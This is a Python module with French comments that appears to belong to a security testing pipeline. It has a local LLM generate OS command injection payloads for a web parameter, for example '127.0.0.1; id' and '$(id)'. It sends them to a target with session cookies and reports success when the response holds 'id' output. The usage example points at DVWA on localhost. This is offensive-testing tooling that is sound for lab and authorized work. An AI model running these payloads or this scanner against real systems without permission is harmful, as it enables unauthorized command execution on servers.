"""
Module de detection agentique d'injection de commande (command injection).

Troisieme technique d'exploitation generique, apres SQLi (manipulation de
requete) et LFI (manipulation de chemin) : ici manipulation de commande
systeme. Meme patron architectural que agent_generic_sqli.py et
agent_generic_lfi.py : le LLM genere les payloads, pas de liste fermee.

Oracle : identique dans l'esprit a ce que le pipeline principal utilise deja
pour les CVE RCE (verification de sortie de commande systeme, type uid=0),
deja utilise manuellement sur vm2 Spring4Shell et par V7 sur Metasploitable
(vsftpd CVE-2011-2523). Ici generalise : au lieu de chercher un marqueur fixe,
on injecte une commande dont la sortie est verifiable par structure (id,
whoami) et on verifie que la reponse contient une sortie de commande
systeme plausible, pas juste le mot cherche.

Usage manuel :
    python3 agent_generic_cmdi.py "http://localhost:8899/vulnerabilities/exec/" \
        --cookie-file /tmp/dvwa_cookies.txt --param ip --method POST
"""
import argparse
import re
import sys
import urllib.parse
import requests
import llm_backend as _llm
import os
OLLAMA_URL = os.environ.get("LLM_BASE_URL", "http://localhost:11434").rstrip("/") + "/api/generate"
MODEL = "qwen2.5:7b"
TEMPERATURE = 0.0


def _oracle_cmdi_generic(ev_baseline: str, ev_injected: str) -> bool:
    """
    Verifie la structure d'une sortie de commande systeme (id/whoami), pas
    une sous-chaine. La sortie de 'id' a un format precis : uid=N(nom)
    gid=N(nom) groups=... Un faux positif (le mot "uid" dans une autre
    page) ne matchera pas ce format complet.
    """
    if ev_baseline.strip() == ev_injected.strip():
        return False
    pattern = r'uid=\d+\([a-zA-Z0-9_-]+\)\s+gid=\d+\([a-zA-Z0-9_-]+\)'
    return bool(re.search(pattern, ev_injected))


def _call_llm(prompt: str) -> str:
    resp = _llm.post(OLLAMA_URL, json={
        "model": MODEL,
        "prompt": prompt,
        "temperature": TEMPERATURE,
        "stream": False,
    }, timeout=60)
    resp.raise_for_status()
    return resp.json().get("response", "")


def _generate_payloads(param: str, baseline_evidence: str, n: int = 5) -> list[str]:
    prompt = f"""Tu es un testeur de securite web. Le parametre '{param}' d'une
application web execute peut-etre une commande systeme sans validation
suffisante (injection de commande OS).

Voici la reponse HTTP normale (baseline) pour une valeur legitime de
'{param}' :
---
{baseline_evidence[:500]}
---

Propose {n} payloads d'injection de commande differents a essayer, dont le
but est de faire executer la commande 'id' en plus ou a la place de la
commande legitime (ex: separateurs ; && || |, sous-commande $(id) ou
backtick). Ne te limite pas a ces exemples si tu as une meilleure idee
adaptee au contexte observe.

IMPORTANT : reponds UNIQUEMENT avec un payload par ligne, precede du
prefixe exact "PAYLOAD: " (sans guillemets, sans numerotation, sans texte
autour). Exemple de format attendu :
PAYLOAD: 127.0.0.1; id
PAYLOAD: 127.0.0.1 && id
"""

    raw = _call_llm(prompt)
    payloads = []
    for line in raw.splitlines():
        line = line.strip()
        if line.startswith("PAYLOAD:"):
            payload = line[len("PAYLOAD:"):].strip()
            if payload:
                payloads.append(payload)
    if not payloads:
        print(f"[generic_cmdi] aucun payload extrait de la reponse LLM brute: {raw[:300]!r}", file=sys.stderr)
    return payloads[:n]


def _fetch(url: str, param: str, value: str, cookies: dict, method: str = "GET") -> str:
    if method.upper() == "POST":
        parsed = urllib.parse.urlparse(url)
        qs = dict(urllib.parse.parse_qsl(parsed.query))
        qs[param] = value
        qs.setdefault("Submit", "Submit")
        r = requests.post(url.split('?')[0], data=qs, cookies=cookies, timeout=15)
    else:
        parsed = urllib.parse.urlparse(url)
        qs = dict(urllib.parse.parse_qsl(parsed.query))
        qs[param] = value
        new_qs = urllib.parse.urlencode(qs)
        full_url = urllib.parse.urlunparse(parsed._replace(query=new_qs))
        r = requests.get(full_url, cookies=cookies, timeout=15)
    return r.text


def test_generic_cmdi(url: str, param: str, cookies: dict, n_payloads: int = 5, method: str = "GET") -> dict:
    parsed = urllib.parse.urlparse(url)
    qs = dict(urllib.parse.parse_qsl(parsed.query))
    baseline_value = qs.get(param, "127.0.0.1")

    ev_baseline = _fetch(url, param, baseline_value, cookies, method)
    payloads = _generate_payloads(param, ev_baseline, n=n_payloads)

    if not payloads:
        return {"success": False, "reason": "aucun payload genere par le LLM",
                "param": param, "payloads_tried": []}

    attempts = []
    for payload in payloads:
        ev_injected = _fetch(url, param, payload, cookies, method)
        success = _oracle_cmdi_generic(ev_baseline, ev_injected)
        attempts.append({
            "payload": payload,
            "oracle_cmdi": success,
            "success": success,
            "evidence_excerpt": ev_injected[:300],
        })
        if success:
            break

    overall_success = any(a["success"] for a in attempts)
    return {
        "success": overall_success,
        "param": param,
        "payloads_tried": attempts,
        "winning_payload": next((a["payload"] for a in attempts if a["success"]), None),
    }


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--param", required=True)
    ap.add_argument("--cookie-file")
    ap.add_argument("--n", type=int, default=5)
    ap.add_argument("--method", default="GET", choices=["GET", "POST"])
    args = ap.parse_args()

    cookies = {}
    if args.cookie_file:
        with open(args.cookie_file) as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split("\t")
                if len(parts) >= 7:
                    cookies[parts[5]] = parts[6]

    import json
    result = test_generic_cmdi(args.url, args.param, cookies, n_payloads=args.n, method=args.method)
    print(json.dumps(result, indent=2, ensure_ascii=False))
